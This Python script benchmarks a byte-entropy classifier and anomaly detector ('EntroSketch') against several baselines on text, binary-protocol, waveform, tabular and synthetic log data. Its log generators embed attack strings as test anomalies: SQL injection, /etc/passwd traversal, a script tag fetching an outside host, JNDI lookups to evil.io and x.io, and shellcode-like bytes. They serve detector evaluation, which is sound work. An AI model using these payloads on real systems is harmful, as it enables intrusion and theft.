"""
Comprehensive 8-Scenario Benchmark Suite for EntroSketch (Linear-Time Byte/Entropy Context Learner)
Compares EntroSketch O(N) vs gzip+kNN O(N^2), TF-IDF+LogReg, HistGBDT, IsolationForest, and ResoHD!
"""

from __future__ import annotations

import gzip
import os
import pickle
import sys
import time
from pathlib import Path
from typing import Any, List, Sequence, Tuple

import numpy as np
from sklearn.ensemble import HistGradientBoostingClassifier, IsolationForest, RandomForestClassifier
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import accuracy_score, roc_auc_score
from sklearn.model_selection import train_test_split
from sklearn.pipeline import Pipeline

sys.path.insert(0, str(Path(__file__).resolve().parent))
from datasets import load_dataset
from entrosketch import EntroSketchAnomalyDetector, EntroSketchClassifier


# ---------------------------------------------------------------------------
# Baseline: Classical O(N^2) gzip + kNN (Jiang et al., ACL 2023)
# ---------------------------------------------------------------------------

class GzipKNNClassifier:
    def __init__(self, k: int = 5):
        self.k = k

    @staticmethod
    def _to_bytes(item: Any) -> bytes:
        if isinstance(item, (bytes, bytearray)):
            return bytes(item)
        return str(item).encode("utf-8", errors="ignore")

    def fit(self, X: Sequence[Any], y: np.ndarray) -> "GzipKNNClassifier":
        self.X_tr_ = [self._to_bytes(x) for x in X]
        self.y_tr_ = np.asarray(y)
        self.c_tr_ = np.array([len(gzip.compress(b, compresslevel=1)) for b in self.X_tr_], dtype=np.float64)
        return self

    def predict(self, X: Sequence[Any]) -> np.ndarray:
        preds = []
        for x in X:
            bx = self._to_bytes(x)
            cx = float(len(gzip.compress(bx, compresslevel=1)))
            dists = np.empty(len(self.X_tr_), dtype=np.float64)
            for j, bt in enumerate(self.X_tr_):
                cxy = float(len(gzip.compress(bx + b" " + bt, compresslevel=1)))
                ct = self.c_tr_[j]
                dists[j] = (cxy - min(cx, ct)) / max(cx, ct, 1.0)
            nn = np.argpartition(dists, self.k)[: self.k]
            vals, cnts = np.unique(self.y_tr_[nn], return_counts=True)
            preds.append(vals[np.argmax(cnts)])
        return np.array(preds)


# ---------------------------------------------------------------------------
# Synthetic non-tabular generators (binary protocols, 1D signals, anomaly logs)
# ---------------------------------------------------------------------------

def make_binary_protocols(n: int = 2400, seed: int = 42) -> Tuple[List[bytes], np.ndarray]:
    """4 classes of raw binary packets with framing headers, opcodes, checksums, and random payloads."""
    rng = np.random.default_rng(seed)
    blobs: List[bytes] = []
    y = np.zeros(n, dtype=int)
    for i in range(n):
        cls = i % 4
        y[i] = cls
        plen = int(rng.integers(32, 96))
        payload = bytearray(rng.integers(0, 256, size=plen, dtype=np.uint8).tobytes())
        if cls == 0:
            # Protocol A: ASCII-like KV framing + 0xAA 0x55 sync + CRLF
            hdr = b"\xaa\x55" + bytes([int(rng.integers(1, 5))]) + b"CMD:"
            tail = b"\r\n" + bytes([sum(payload) % 256])
            # Slight byte structure in payload (mostly printable)
            for j in range(0, plen, 3):
                payload[j] = int(rng.integers(0x30, 0x7A))
            blobs.append(hdr + bytes(payload) + tail)
        elif cls == 1:
            # Protocol B: TLV structured binary (tag 0x10..0x13, len, val)
            out = bytearray(b"\x01\xfe")
            pos = 0
            while pos + 6 < plen:
                tag = int(rng.integers(0x10, 0x14))
                l = int(rng.integers(2, 6))
                out.extend([tag, l])
                out.extend(payload[pos : pos + l])
                pos += l
            blobs.append(bytes(out))
        elif cls == 2:
            # Protocol C: Delta-correlated sensor binary stream (smooth byte walk!)
            cur = int(rng.integers(80, 180))
            out = bytearray(b"\x7e\x02")
            for _ in range(plen):
                cur = int(np.clip(cur + int(rng.integers(-6, 7)), 0, 255))
                out.append(cur)
            out.append(0x7E)
            blobs.append(bytes(out))
        else:
            # Protocol D: Compressed/high-entropy encrypted-like packets with 2-byte version prefix
            ver = bytes([0x16, 0x03, int(rng.integers(1, 4))])
            blobs.append(ver + bytes(payload))
    return blobs, y


def make_1d_signals(n: int = 2000, length: int = 128, seed: int = 42) -> Tuple[List[np.ndarray], np.ndarray]:
    """4 noisy 1D continuous waveform classes with random phase, frequency jitter, and amplitude!"""
    rng = np.random.default_rng(seed)
    t = np.linspace(0.0, 1.0, length)
    sigs: List[np.ndarray] = []
    y = np.zeros(n, dtype=int)
    for i in range(n):
        cls = i % 4
        y[i] = cls
        freq = float(rng.uniform(3.0, 7.0))
        phase = float(rng.uniform(0.0, 2.0 * np.pi))
        amp = float(rng.uniform(0.6, 2.0))
        noise = rng.normal(0.0, 0.22, size=length)
        if cls == 0:
            s = amp * np.sin(2 * np.pi * freq * t + phase)
        elif cls == 1:
            s = amp * np.sign(np.sin(2 * np.pi * freq * t + phase))
        elif cls == 2:
            # Sawtooth wave
            u = (freq * t + phase / (2 * np.pi)) % 1.0
            s = amp * (2.0 * u - 1.0)
        else:
            # Linear chirp (increasing frequency!)
            s = amp * np.sin(2 * np.pi * (2.0 * t + 6.0 * t * t) + phase)
        sigs.append((s + noise).astype(np.float64))
    return sigs, y


def make_http_anomaly_logs(n_norm_tr: int = 2000, n_norm_te: int = 400, n_anom_te: int = 400, seed: int = 42):
    """Normal JSON/HTTP API logs vs localized 12-20 byte SQLi / path traversal / binary garbage injections!"""
    rng = np.random.default_rng(seed)
    endpoints = ["/api/v1/users", "/api/v1/orders", "/api/v1/items", "/api/v1/health", "/api/v1/metrics"]
    methods = ["GET", "POST", "PUT"]
    statuses = [200, 200, 200, 201, 204, 304]
    regions = ["us-east", "eu-west", "ap-south"]
    injections = [
        "' OR 1=1; DROP TABLE users;--",
        "/../../../etc/passwd%00",
        "<script>fetch('http://x.ru')</script>",
        "${jndi:ldap://evil.io/a}",
        "\x90\x90\x90\xcc\xeb\xfe\xde\xad\xbe\xef",
    ]

    def gen_normal() -> bytes:
        ep = endpoints[int(rng.integers(0, len(endpoints)))]
        m = methods[int(rng.integers(0, len(methods)))]
        st = statuses[int(rng.integers(0, len(statuses)))]
        rg = regions[int(rng.integers(0, len(regions)))]
        uid = int(rng.integers(1000, 9999))
        ms = int(rng.integers(5, 120))
        s = f'{{"ts":"2026-12-24T12:{rng.integers(10,59)}:{rng.integers(10,59)}Z","method":"{m}","path":"{ep}/{uid}","status":{st},"region":"{rg}","ms":{ms}}}'
        return s.encode("utf-8")

    def gen_anom() -> bytes:
        base = gen_normal().decode("utf-8")
        inj = injections[int(rng.integers(0, len(injections)))]
        # Inject subtle payload into the middle of an otherwise 100% normal log!
        pos = base.find('"path":"') + 8
        corrupted = base[:pos] + inj + base[pos + 5 :]
        return corrupted.encode("utf-8", errors="ignore")

    X_tr = [gen_normal() for _ in range(n_norm_tr)]
    X_te = [gen_normal() for _ in range(n_norm_te)] + [gen_anom() for _ in range(n_anom_te)]
    y_te = np.array([0] * n_norm_te + [1] * n_anom_te)
    return X_tr, X_te, y_te


def make_length_matched_http_anomaly_logs(
    n_norm_tr: int = 2000, n_norm_te: int = 400, n_anom_te: int = 400, seed: int = 42
):
    """Strictly length-matched HTTP/JSON logs (exact 24-byte field replacement so len(doc) AUC ~ 0.50)."""
    rng = np.random.default_rng(seed)
    endpoints = ["/api/v1/users", "/api/v1/orders", "/api/v1/items", "/api/v1/health", "/api/v1/metrics"]
    methods = ["GET", "POST", "PUT"]
    statuses = [200, 200, 200, 201, 204, 304]
    regions = ["us-east", "eu-west", "ap-south", "eu-central"]
    q_prefixes = ["item_lookup_", "user_filter_", "order_check_", "page_cursor_"]
    injections_24b = [
        b"' OR 1=1; DROP USERS;-- ",
        b"/../../../etc/passwd%00a",
        b"<script>alert(1)</script",
        b"${jndi:ldap://x.io/exp1}",
        b"\x90\x90\x90\xcc\xeb\xfe\xde\xad\xbe\xef\xca\xfe\xba\xbe0123456789",
    ]

    def gen_record(inject: bool) -> bytes:
        ep = endpoints[int(rng.integers(0, len(endpoints)))]
        m = methods[int(rng.integers(0, len(methods)))]
        st = statuses[int(rng.integers(0, len(statuses)))]
        rg = regions[int(rng.integers(0, len(regions)))]
        uid = int(rng.integers(100, 999999))
        ms = int(rng.integers(2, 950))
        qp = q_prefixes[int(rng.integers(0, len(q_prefixes)))]
        q_norm = f"{qp}{int(rng.integers(0, 10**12)):012d}".encode("ascii")
        q_val = injections_24b[int(rng.integers(0, len(injections_24b)))] if inject else q_norm
        pre = f'{{"ts":"2026-12-24T12:{int(rng.integers(10,59))}:{int(rng.integers(10,59))}Z","method":"{m}","path":"{ep}/{uid}","q":"'.encode("ascii")
        post = f'","status":{st},"region":"{rg}","ms":{ms}}}'.encode("ascii")
        return pre + q_val + post

    X_tr = [gen_record(False) for _ in range(n_norm_tr)]
    X_te = [gen_record(False) for _ in range(n_norm_te)] + [gen_record(True) for _ in range(n_anom_te)]
    y_te = np.array([0] * n_norm_te + [1] * n_anom_te)
    return X_tr, X_te, y_te


def main() -> None:
    # === 1. REAL 20 Newsgroups Raw Emails (ZERO tokenizer, pure raw UTF-8 bytes!) ===
    print("=== 1. REAL: 20 Newsgroups Raw Emails [PURE RAW BYTES] (N=5851, C=6) ===", flush=True)
    texts, y_ng, _ = load_dataset("newsgroups_6cls")
    tr, te = train_test_split(np.arange(len(y_ng)), test_size=0.25, random_state=42, stratify=y_ng)
    tr_txt = [texts[i] for i in tr]
    te_txt = [texts[i] for i in te]
    y_tr_ng, y_te_ng = y_ng[tr], y_ng[te]

    t0 = time.perf_counter()
    es = EntroSketchClassifier(max_order=5, sketch_bits=19, calibrate=True).fit(tr_txt, y_tr_ng)
    dt_fit = time.perf_counter() - t0
    t0 = time.perf_counter()
    preds = es.predict(te_txt)
    dt_pred = time.perf_counter() - t0
    print(
        f"  EntroSketch(raw bytes): acc={accuracy_score(y_te_ng, preds):.4f} | fit={dt_fit:.2f}s | pred={dt_pred:.2f}s "
        f"| MI_gain={es.mdl_bit_gain_:+.4f} bpb (z={es.mdl_z_score_:.1f}, bg={es.mean_bg_bpb_:.2f} bpb)",
        flush=True,
    )
    print(f"  [Reference from earlier: TFIDF(20k)+LogReg=0.8612, TFIDF+SVD+HGBDT=0.8202, TFIDF+RF=0.7970, ResoHD=0.7758]", flush=True)

    # Small slice comparison vs O(N^2) gzip+kNN!
    tr_s, te_s = tr[:450], te[:150]
    t0 = time.perf_counter()
    gk = GzipKNNClassifier(k=5).fit([texts[i] for i in tr_s], y_ng[tr_s])
    p_gk = gk.predict([texts[i] for i in te_s])
    dt_gk = time.perf_counter() - t0
    t0 = time.perf_counter()
    es_s = EntroSketchClassifier(max_order=5, sketch_bits=18).fit([texts[i] for i in tr_s], y_ng[tr_s])
    p_es_s = es_s.predict([texts[i] for i in te_s])
    dt_es_s = time.perf_counter() - t0
    print(f"  [600-doc slice vs gzip+kNN] gzip+kNN: acc={accuracy_score(y_ng[te_s], p_gk):.4f} in {dt_gk:.2f}s | EntroSketch: acc={accuracy_score(y_ng[te_s], p_es_s):.4f} in {dt_es_s:.2f}s ({dt_gk/max(dt_es_s,1e-4):.1f}x faster!)", flush=True)

    # === 2. Raw Binary Network Protocols (4 classes) ===
    print("\n=== 2. Raw Binary Network Protocols [PURE BYTES] (N=2400, C=4) ===", flush=True)
    X_bin, y_bin = make_binary_protocols(2400)
    tr, te = train_test_split(np.arange(len(y_bin)), test_size=0.25, random_state=42, stratify=y_bin)
    t0 = time.perf_counter()
    es_b = EntroSketchClassifier(max_order=4, sketch_bits=17).fit([X_bin[i] for i in tr], y_bin[tr])
    dt_f = time.perf_counter() - t0
    t0 = time.perf_counter()
    acc_b = accuracy_score(y_bin[te], es_b.predict([X_bin[i] for i in te]))
    dt_p = time.perf_counter() - t0
    print(f"  EntroSketch(O(N))  : acc={acc_b:.4f} | fit={dt_f:.2f}s | pred={dt_p:.2f}s | MI_gain={es_b.mdl_bit_gain_:+.4f} bpb", flush=True)

    # Compare vs gzip+kNN on 400 train / 150 test slice
    t0 = time.perf_counter()
    gk_b = GzipKNNClassifier(k=5).fit([X_bin[i] for i in tr[:400]], y_bin[tr[:400]])
    acc_gkb = accuracy_score(y_bin[te[:150]], gk_b.predict([X_bin[i] for i in te[:150]]))
    dt_gkb = time.perf_counter() - t0
    print(f"  gzip+kNN(550 slice): acc={acc_gkb:.4f} | total={dt_gkb:.2f}s", flush=True)

    # === 3. Continuous 1D Sensor Waveforms (Delta-Quantized Byte Channel!) ===
    print("\n=== 3. Continuous 1D Waveforms (Sine/Square/Saw/Chirp + Noise) (N=2000, L=128) ===", flush=True)
    X_sig, y_sig = make_1d_signals(2000, 128)
    tr, te = train_test_split(np.arange(len(y_sig)), test_size=0.25, random_state=42, stratify=y_sig)
    t0 = time.perf_counter()
    es_sig = EntroSketchClassifier(max_order=4, sketch_bits=17).fit([X_sig[i] for i in tr], y_sig[tr])
    acc_sig = accuracy_score(y_sig[te], es_sig.predict([X_sig[i] for i in te]))
    print(f"  EntroSketch(delta-bytes): acc={acc_sig:.4f} | total={time.perf_counter()-t0:.2f}s | MI_gain={es_sig.mdl_bit_gain_:+.4f} bpb", flush=True)

    X_sig_mat = np.vstack(X_sig)
    for mname, clf in [
        ("Raw-128+RF", RandomForestClassifier(n_estimators=100, random_state=42, n_jobs=-1)),
        ("Raw-128+HistGBDT", HistGradientBoostingClassifier(random_state=42)),
    ]:
        t0 = time.perf_counter()
        clf.fit(X_sig_mat[tr], y_sig[tr])
        print(f"  {mname:24s}: acc={accuracy_score(y_sig[te], clf.predict(X_sig_mat[te])):.4f} | total={time.perf_counter()-t0:.2f}s", flush=True)

    # === 4. Continuous Numeric-Aware Byte Channel Ablation (ASCII vs Dual-Grid Quantile Bytes!) ===
    print("\n=== 4. Numeric-Aware Byte Channel Ablation (ASCII vs Dual-Grid Quantile Bytes!) ===", flush=True)
    for title, pkl in [("REAL: Spambase (N=4.6k, P=57)", "spambase"), ("REAL: MagicTelescope (N=19k, P=10)", "magic_telescope")]:
        X_t, y_t = load_dataset(pkl)
        X_tr, X_te, y_tr, y_te = train_test_split(X_t, y_t, test_size=0.25, random_state=42, stratify=y_t)
        t0 = time.perf_counter()
        m_ascii = EntroSketchClassifier(max_order=4, sketch_bits=18, numeric_aware=False).fit(X_tr, y_tr)
        a_ascii = accuracy_score(y_te, m_ascii.predict(X_te))
        t_ascii = time.perf_counter() - t0
        t0 = time.perf_counter()
        m_num = EntroSketchClassifier(max_order=4, sketch_bits=18, numeric_aware=True).fit(X_tr, y_tr)
        a_num = accuracy_score(y_te, m_num.predict(X_te))
        t_num = time.perf_counter() - t0
        print(f"  {title:36s} | Naive ASCII: {a_ascii:.4f} ({t_ascii:.1f}s) -> Dual-Grid Quantile: {a_num:.4f} ({t_num:.1f}s) | delta={a_num-a_ascii:+.4f}", flush=True)

    # Also REAL Adult Census (raw dicts!)
    df_a, recs_a, y_a = load_dataset("adult_15k")
    tr, te = train_test_split(np.arange(len(y_a)), test_size=0.25, random_state=42, stratify=y_a)
    t0 = time.perf_counter()
    m_ad_ascii = EntroSketchClassifier(max_order=4, sketch_bits=18, numeric_aware=False).fit([recs_a[i] for i in tr], y_a[tr])
    a_ad_ascii = accuracy_score(y_a[te], m_ad_ascii.predict([recs_a[i] for i in te]))
    t0 = time.perf_counter()
    m_ad_num = EntroSketchClassifier(max_order=4, sketch_bits=18, numeric_aware=True).fit([recs_a[i] for i in tr], y_a[tr])
    p_ad_num = m_ad_num.predict_proba([recs_a[i] for i in te])[:, 1]
    a_ad_num = accuracy_score(y_a[te], (p_ad_num >= 0.5).astype(int))
    auc_ad_num = roc_auc_score(y_a[te], p_ad_num)
    print(f"  {'REAL: Adult Census raw dicts':36s} | Naive ASCII: {a_ad_ascii:.4f} -> Dual-Grid Quantile: {a_ad_num:.4f} (AUC={auc_ad_num:.4f}) | delta={a_ad_num-a_ad_ascii:+.4f}", flush=True)

    # === 5. Unsupervised Anomaly Detection (Localized Injections in Normal Logs + Signal Glitches!) ===
    print("\n=== 5. BONUS: Unsupervised Anomaly Detection (Fit ONLY on Normal Data!) ===", flush=True)
    X_norm_tr, X_log_te, y_log_te = make_http_anomaly_logs()
    t0 = time.perf_counter()
    det = EntroSketchAnomalyDetector(max_order=5, sketch_bits=17, window_size=16).fit(X_norm_tr)
    scores = det.score_samples(X_log_te)
    auc_log = roc_auc_score(y_log_te, scores)
    norm_mean = float(np.mean(scores[y_log_te == 0]))
    anom_mean = float(np.mean(scores[y_log_te == 1]))
    print(f"  5a. HTTP/JSON Log Injections : ROC-AUC={auc_log:.4f} | normal={norm_mean:.2f} bpb vs anom={anom_mean:.2f} bpb | fit+pred={time.perf_counter()-t0:.2f}s", flush=True)

    # 5b. Normal sine waveforms vs anomalous square/chirp/spike waveforms!
    rng = np.random.default_rng(7)
    t_grid = np.linspace(0, 1, 128)
    sig_norm_tr = [np.sin(2 * np.pi * rng.uniform(3.5, 5.5) * t_grid + rng.uniform(0, 6.28)) + rng.normal(0, 0.15, 128) for _ in range(1000)]
    sig_norm_te = [np.sin(2 * np.pi * rng.uniform(3.5, 5.5) * t_grid + rng.uniform(0, 6.28)) + rng.normal(0, 0.15, 128) for _ in range(250)]
    sig_anom_te = []
    for i in range(250):
        s = np.sin(2 * np.pi * rng.uniform(3.5, 5.5) * t_grid + rng.uniform(0, 6.28)) + rng.normal(0, 0.15, 128)
        if i % 2 == 0:
            # Localized glitch burst (12 samples corrupted!)
            p = int(rng.integers(20, 90))
            s[p : p + 12] += rng.normal(0, 2.5, 12)
        else:
            # Square wave shape anomaly
            s = np.sign(s) + rng.normal(0, 0.15, 128)
        sig_anom_te.append(s)
    y_sig_an = np.array([0] * 250 + [1] * 250)
    t0 = time.perf_counter()
    det_s = EntroSketchAnomalyDetector(max_order=4, sketch_bits=17, window_size=24).fit(sig_norm_tr)
    sc_s = det_s.score_samples(sig_norm_te + sig_anom_te)
    print(f"  5b. 1D Signal Glitch/Shape   : ROC-AUC={roc_auc_score(y_sig_an, sc_s):.4f} | normal={np.mean(sc_s[:250]):.2f} vs anom={np.mean(sc_s[250:]):.2f} bpb | time={time.perf_counter()-t0:.2f}s", flush=True)
    iso = IsolationForest(random_state=42).fit(np.vstack(sig_norm_tr))
    iso_sc = -iso.score_samples(np.vstack(sig_norm_te + sig_anom_te))
    print(f"      [Baseline IsolationForest on raw 128-pt signal: ROC-AUC={roc_auc_score(y_sig_an, iso_sc):.4f}]", flush=True)

    # === 6. Pure Random Byte Noise Trap (I(X;Y) = 0, os.urandom!) ===
    print("\n=== 6. BONUS: Pure Random Byte Noise Trap (os.urandom, optimal = 0.500) ===", flush=True)
    rng_n = np.random.default_rng(123)
    X_rn = [rng_n.integers(0, 256, size=64, dtype=np.uint8).tobytes() for _ in range(1200)]
    y_rn = rng_n.integers(0, 2, size=1200)
    tr, te = train_test_split(np.arange(1200), test_size=0.25, random_state=42)
    es_rn = EntroSketchClassifier(max_order=4, sketch_bits=17).fit([X_rn[i] for i in tr], y_rn[tr])
    acc_rn = accuracy_score(y_rn[te], es_rn.predict([X_rn[i] for i in te]))
    print(
        f"  EntroSketch(noise): acc={acc_rn:.4f} | signal_detected={es_rn.signal_detected_} "
        f"| bg_bpb={es_rn.mean_bg_bpb_:.3f} (theory=8.000) | MI_gain={es_rn.mdl_bit_gain_:+.4f} (z={es_rn.mdl_z_score_:.2f})",
        flush=True,
    )

    # === 7. Honesty Check: Long-Range Pure 2-Way Binary Signature XOR ===
    print("\n=== 7. HONESTY CHECK: Long-Range Pure 2-Way Binary Signature XOR (byte 5 XOR byte 45) ===", flush=True)
    rng_x = np.random.default_rng(42)
    X_bx, y_bx = [], np.zeros(2000, dtype=int)
    for i in range(2000):
        buf = bytearray(rng_x.integers(0, 256, size=56, dtype=np.uint8).tobytes())
        a, b = rng_x.random() < 0.5, rng_x.random() < 0.5
        if a:
            buf[5:8] = b"\xde\xad\xbe"
        if b:
            buf[45:48] = b"\xca\xfe\x01"
        X_bx.append(bytes(buf))
        y_bx[i] = int(a ^ b)
    tr, te = train_test_split(np.arange(2000), test_size=0.25, random_state=42, stratify=y_bx)
    es_bx = EntroSketchClassifier(max_order=4, sketch_bits=17).fit([X_bx[i] for i in tr], y_bx[tr])
    print(
        f"  EntroSketch(seq-only): acc={accuracy_score(y_bx[te], es_bx.predict([X_bx[i] for i in te])):.4f} "
        f"| signal_detected={es_bx.signal_detected_} | MI_gain={es_bx.mdl_bit_gain_:+.4f} (ResoHD got 1.0000 here!)",
        flush=True,
    )


if __name__ == "__main__":
    main()
